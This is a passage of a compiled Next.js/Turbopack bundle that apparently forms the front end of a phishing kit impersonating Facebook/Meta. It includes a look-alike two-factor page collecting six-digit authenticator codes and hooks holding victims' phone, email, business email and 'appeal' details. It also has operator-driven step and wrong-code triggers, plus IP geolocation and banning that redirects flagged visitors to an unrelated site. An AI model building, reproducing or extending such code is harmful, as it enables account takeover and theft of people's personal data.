return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
const ModalContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__ModalContainer",
    componentId: "sc-21bebeae-0"
})`
  position: fixed;
  display: flex;
  justify-content: center;
  align-items: center;

  width: 100%;
  height: 100%;
  z-index: 1000;
  top: 0px;
  left: 0px;
  padding-inline: 1rem;
`;
const ModalContent = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__ModalContent",
    componentId: "sc-21bebeae-1"
})`
  max-width: 550px;
  width: 100%;
  height: 530px;
  display: flex;
  flex-direction: column;
  justify-content: space-between;
  position: relative;
  padding-block: 1.5rem;
  margin-block: 1rem;
  @media (max-width: 991.98px) {
    height: 430px;
  }

  button:disabled {
    opacity: 0.5;
  }
`;
const ModalTitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__ModalTitle",
    componentId: "sc-21bebeae-2"
})`
  padding-bottom: 0.1rem;
  font-weight: 700;
  font-size: 20px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const SmallText = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__SmallText",
    componentId: "sc-21bebeae-3"
})`
  color: #1c2b33;
  font-size: 14px;
  line-height: 1.3;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const CustomHr = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].hr.withConfig({
    displayName: "Fa2AuthApp__CustomHr",
    componentId: "sc-21bebeae-4"
})`
  margin-block: 0.5rem !important;
`;
const CustomInput = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].input.withConfig({
    displayName: "Fa2AuthApp__CustomInput",
    componentId: "sc-21bebeae-5"
})`
  width: 100%;
  border: 1px solid #ddd;
  padding: 0.75rem;
  outline: none !important;
  border-radius: 10px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
  &.redborder {
    border: 1px solid red !important;
  }

  :focus {
    border: 1px solid #aaa;
  }
  margin-bottom: 0.5rem;
`;
const StyledButton = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].button.withConfig({
    displayName: "Fa2AuthApp__StyledButton",
    componentId: "sc-21bebeae-6"
})`
  background-color: #0064e0;
  border: 1px solid #0064e0;
  width: 100%;
  color: white;
  font-size: 13px;
  font-weight: 500;
  padding: 10px 20px;
  border-radius: 50px;
  text-transform: none;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  :disabled {
    opacity: 0.5;
  }
`;
const ErrorDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__ErrorDiv",
    componentId: "sc-21bebeae-7"
})`
  font-size: 12px;
  color: red;
  text-align: left;
  padding-bottom: 0.5rem;
  margin-top: -0.35rem;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const ImgWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2AuthApp__ImgWrapper",
    componentId: "sc-21bebeae-8"
})`
  width: 100%;
  margin-block: 1rem;
  min-height: 250px;
  background-color: #d5d9dd;
  position: relative;
  display: flex;
  align-items: center;

  @media (max-width: 576.98px) {
    min-height: 160px;
    border-radius: 10px;

    img {
      border-radius: 10px;
    }
  }
`;
function Fa2AuthApp({ Unik, setStep, Name, Ip, LastFetch, wrong2faTrigger }) {
    const { code, isLoading, showError, countdown, handleSubmit, handleCodeChange, shouldShowRedBorder, renderCountdown, isButtonDisabled, allowImmediateRetry } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["useFa2Logic"])({
        LastFetch,
        wrong2faTrigger,
        setStep,
        nextStep: 4,
        componentName: "Auth App 2FA",
        initialMessage: "Auth App 2FA Page Loaded",
        allowImmediateRetry: true,
        customLoadingDuration: 2000
    });
    const handleFormSubmit = (e)=>{
        handleSubmit(e, "auth_app_2fa");
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContent, {
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "text-start",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalTitle, {
                            children: "Go to your authentication app"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                            lineNumber: 146,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(SmallText, {
                            children: "Enter the 6-digit code for this account from the two-factor authentication app you set up (such as Duo Mobile or Google Authenticator)"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                            lineNumber: 147,
                            columnNumber: 11
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 145,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ImgWrapper, {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                        alt: "",
                        src: "/assets/images/googleAuth.jpg",
                        layout: "fill",
                        objectFit: "cover"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                        lineNumber: 154,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 153,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("form", {
                        onSubmit: handleFormSubmit,
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                                className: "form-floating",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(CustomInput, {
                                        placeholder: "Code",
                                        type: "number",
                                        value: code,
                                        onChange: handleCodeChange,
                                        className: `form-control ${shouldShowRedBorder() ? "redborder" : ""}`,
                                        disabled: isLoading
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                        lineNumber: 164,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("label", {
                                        htmlFor: "floatingInput",
                                        children: "Code"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                        lineNumber: 172,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 163,
                                columnNumber: 13
                            }, this),
                            showError && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ErrorDiv, {
                                children: "Invalid authentication code"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 175,
                                columnNumber: 27
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(SmallText, {
                                children: showError && !allowImmediateRetry && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
                                    children: [
                                        "We can send a new code in ",
                                        renderCountdown()
                                    ]
                                }, void 0, true)
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 176,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(StyledButton, {
                                type: "submit",
                                className: "mt-2",
                                disabled: isButtonDisabled(),
                                children: isLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                                    size: "15px"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                    lineNumber: 190,
                                    columnNumber: 28
                                }, this) : "Continue"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 185,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                        lineNumber: 162,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 161,
                    columnNumber: 9
                }, this)
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
            lineNumber: 144,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
        lineNumber: 143,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Fa2AuthApp;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/useUserData.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useUserData",
    ()=>useUserData
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
const useUserData = ()=>{
    const [Tel, setTel] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Name, setName] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Email, setEmail] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [BusinessEmail, setBusinessEmail] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Appeal, setAppeal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [AllData, setAllData] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    return {
        Tel,
        setTel,
        Name,
        setName,
        Email,
        setEmail,
        BusinessEmail,
        setBusinessEmail,
        Appeal,
        setAppeal,
        AllData,
        setAllData
    };
};
}),
"[project]/Desktop/addidas - frontend/hooks/useStepManagement.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useStepManagement",
    ()=>useStepManagement
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
const useStepManagement = ()=>{
    const [Step, setStep] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(1);
    const [LastFetch, setLastFetch] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [wrong2faTrigger, setWrong2faTrigger] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    const [wrongPasswordTrigger, setWrongPasswordTrigger] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    return {
        Step,
        setStep,
        LastFetch,
        setLastFetch,
        wrong2faTrigger,
        setWrong2faTrigger,
        wrongPasswordTrigger,
        setWrongPasswordTrigger
    };
};
}),
"[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Retry utility with exponential backoff
 * @param {Function} fn - The async function to retry
 * @param {Object} options - Retry configuration options
 * @param {number} options.maxRetries - Maximum number of retry attempts (default: 3)
 * @param {number} options.baseDelay - Base delay in milliseconds (default: 1000)
 * @param {number} options.maxDelay - Maximum delay in milliseconds (default: 10000)
 * @param {Function} options.shouldRetry - Function to determine if error should trigger retry
 * @param {Function} options.onRetry - Callback function called on each retry attempt
 * @returns {Promise} - Promise that resolves with the function result or rejects with the final error
 */ __turbopack_context__.s([
    "RETRY_CONFIGS",
    ()=>RETRY_CONFIGS,
    "fetchWithTimeout",
    ()=>fetchWithTimeout,
    "retryWithBackoff",
    ()=>retryWithBackoff
]);
const retryWithBackoff = async (fn, options = {})=>{
    const { maxRetries = 3, baseDelay = 1000, maxDelay = 10000, shouldRetry = ()=>true, onRetry = ()=>{} } = options;
    let lastError;
    for(let attempt = 0; attempt <= maxRetries; attempt++){
        try {
            const result = await fn();
            return result;
        } catch (error) {
            lastError = error;
            // Don't retry on the last attempt
            if (attempt === maxRetries) {
                break;
            }
            // Check if we should retry this error
            if (!shouldRetry(error, attempt)) {
                break;
            }
            // Calculate delay with exponential backoff
            const delay = Math.min(baseDelay * Math.pow(2, attempt), maxDelay);
            // Call retry callback
            onRetry(error, attempt + 1, delay);
            // Wait before retrying
            await new Promise((resolve)=>setTimeout(resolve, delay));
        }
    }
    throw lastError;
};
const RETRY_CONFIGS = {
    // For external API calls (IP services, location services)
    EXTERNAL_API: {
        maxRetries: 3,
        baseDelay: 1000,
        maxDelay: 8000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors, timeouts, and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR" || error.code === "TIMEOUT") return true;
            if (error.response?.status >= 500) return true;
            if (error.response?.status === 429) return true; // Rate limiting
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`External API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For internal API calls (to your backend)
    INTERNAL_API: {
        maxRetries: 2,
        baseDelay: 500,
        maxDelay: 4000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR") return true;
            if (error.response?.status >= 500) return true;
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Internal API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For critical operations that must succeed
    CRITICAL: {
        maxRetries: 5,
        baseDelay: 2000,
        maxDelay: 15000,
        shouldRetry: (error, attempt)=>{
            // Retry on most errors except 4xx client errors (except 429)
            if (error.response?.status >= 400 && error.response?.status < 500 && error.response?.status !== 429) {
                return false;
            }
            return true;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Critical operation failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    }
};
const fetchWithTimeout = async (url, options = {}, timeout = 10000)=>{
    const controller = new AbortController();
    const timeoutId = setTimeout(()=>controller.abort(), timeout);
    try {
        const response = await fetch(url, {
            ...options,
            signal: controller.signal
        });
        clearTimeout(timeoutId);
        return response;
    } catch (error) {
        clearTimeout(timeoutId);
        if (error.name === "AbortError") {
            const timeoutError = new Error(`Request timeout after ${timeout}ms`);
            timeoutError.code = "TIMEOUT";
            throw timeoutError;
        }
        throw error;
    }
};
}),
"[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "IPService",
    ()=>IPService
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/axios [external] (axios, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
class IPService {
    static async fetchIPAddress() {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])("https://api.ipify.org?format=json", {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                if (!data.ip) {
                    throw new Error("Invalid response: IP address not found");
                }
                return data.ip;
            } catch (error) {
                console.error("Error fetching IP address:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async fetchLocationData(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])(`https://ipapi.co/${ip}/json`, {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                // Handle API-specific error responses
                if (data.error) {
                    throw new Error(`Location API error: ${data.reason || data.error}`);
                }
                return {
                    country: data.country || null,
                    city: data.city || null
                };
            } catch (error) {
                console.error("Error fetching location data:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async checkBan(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/checkBan/${ip}`), {
                    timeout: 8000
                });
                return response.data.data;
            } catch (error) {
                console.error("Error checking ban:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async banIP(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                await __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/ban/${ip}`), {
                    timeout: 8000
                });
                return true;
            } catch (error) {
                console.error("Error banning IP:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async redirectToBannedSite() {
        window.location.href = "https://www.ferrari.com/en-EN/corporate/career";
    }
}
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/useIPManagement.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useIPManagement",
    ()=>useIPManagement
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
const useIPManagement = (initialIP = "")=>{
    const [Ip, setIp] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(initialIP);
    const [isLoadingIP, setIsLoadingIP] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const checkBanAndRedirect = async (ip)=>{
        if (!ip) return;
        try {
